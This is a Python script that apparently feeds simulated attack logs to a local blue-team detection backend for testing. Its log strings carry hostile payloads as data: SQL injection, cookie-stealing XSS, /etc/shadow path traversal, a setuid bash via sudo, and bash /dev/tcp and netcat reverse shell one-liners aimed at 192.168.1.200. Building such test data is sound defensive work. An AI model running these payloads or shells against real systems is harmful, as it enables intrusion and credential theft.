#!/usr/bin/env python3
"""
Blue Team Defense System - Python Attack Simulator
Sends realistic attack log batches to the backend
"""

import requests
import time
import random
import sys

BACKEND = "http://localhost:4000"
AGENT_ID = "sim-python-agent"

ATTACKER_IPS = ["192.168.1.100", "10.0.0.55", "203.0.113.42", "198.51.100.7", "172.16.0.99"]

def send_log(source, raw_log, ip=None):
    try:
        r = requests.post(f"{BACKEND}/api/logs", json={
            "agent_id": AGENT_ID,
            "source": source,
            "raw_log": raw_log,
            "ip_address": ip,
        }, timeout=5)
        return r.json()
    except Exception as e:
        print(f"  Error: {e}")
        return None

def simulate_ssh_brute_force(ip, count=10):
    print(f"[SSH Brute Force] {count} attempts from {ip}")
    users = ["root", "admin", "ubuntu", "ec2-user", "test"]
    for i in range(count):
        user = random.choice(users)
        port = random.randint(40000, 60000)
        log = f"Apr  8 10:{i:02d}:00 server sshd[{1000+i}]: Failed password for {user} from {ip} port {port} ssh2"
        send_log("auth", log, ip)
        time.sleep(0.1)

def simulate_suspicious_login(ip):
    print(f"[Suspicious Login] root login from {ip}")
    log = f"Apr  8 10:05:00 server sshd[2000]: Accepted password for root from {ip} port 22 ssh2"
    send_log("auth", log, ip)

def simulate_privilege_escalation():
    print("[Privilege Escalation] sudo abuse")
    logs = [
        "Apr  8 10:06:00 server sudo: attacker : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash",
        "Apr  8 10:06:05 server sudo: attacker : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=chmod +s /bin/bash",
        "Apr  8 10:06:10 server sudo:  attacker : authentication failure; logname=attacker uid=1001 euid=0 tty=/dev/pts/0",
        "Apr  8 10:06:15 server sudo:  attacker : authentication failure; logname=attacker uid=1001 euid=0 tty=/dev/pts/0",
        "Apr  8 10:06:20 server sudo:  attacker : authentication failure; logname=attacker uid=1001 euid=0 tty=/dev/pts/0",
    ]
    for log in logs:
        send_log("auth", log)
        time.sleep(0.1)

def simulate_web_attacks(ip):
    print(f"[Web Attacks] SQLi + XSS from {ip}")
    attacks = [
        f"GET /search?q=1'+OR+'1'='1 HTTP/1.1",
        f"GET /user?id=1+UNION+SELECT+username,password+FROM+users-- HTTP/1.1",
        f"POST /login?user=admin'-- HTTP/1.1",
        f"GET /page?name=<script>alert(document.cookie)</script> HTTP/1.1",
        f"GET /img?src=javascript:alert(1) HTTP/1.1",
        f"GET /file?path=../../../../etc/shadow HTTP/1.1",
    ]
    for req in attacks:
        log = f'{ip} - - [08/Apr/2026:10:07:00 +0000] "{req}" 200 512'
        send_log("web", log, ip)
        time.sleep(0.15)

def simulate_dos(ip, count=120):
    print(f"[DoS Flood] {count} requests from {ip}")
    for i in range(count):
        log = f'{ip} - - [08/Apr/2026:10:09:00 +0000] "GET / HTTP/1.1" 200 1024'
        send_log("web", log, ip)
    print(f"  Sent {count} requests")

def simulate_reverse_shell():
    print("[Reverse Shell] Detected in syslog")
    logs = [
        "Apr  8 10:10:00 server kernel: [12345.678] bash -i >& /dev/tcp/192.168.1.200/4444 0>&1",
        "Apr  8 10:10:01 server kernel: [12346.000] nc -e /bin/bash 192.168.1.200 4444",
    ]
    for log in logs:
        send_log("system", log)
        time.sleep(0.1)

def main():
    print(f"🎯 Blue Team Attack Simulator")
    print(f"   Backend: {BACKEND}")
    print(f"   Agent:   {AGENT_ID}")
    print()

    # Check backend
    try:
        requests.get(f"{BACKEND}/health", timeout=3)
    except:
        print("❌ Backend not reachable. Is it running?")
        sys.exit(1)

    ip1, ip2, ip3, ip4, ip5 = ATTACKER_IPS

    simulate_ssh_brute_force(ip1, 10)
    time.sleep(0.5)

    simulate_suspicious_login(ip2)
    time.sleep(0.5)

    simulate_privilege_escalation()
    time.sleep(0.5)

    simulate_web_attacks(ip3)
    time.sleep(0.5)

    simulate_dos(ip5, 120)
    time.sleep(0.5)

    simulate_reverse_shell()

    print()
    print("✅ Simulation complete. Check http://localhost:3000")

if __name__ == "__main__":
    main()
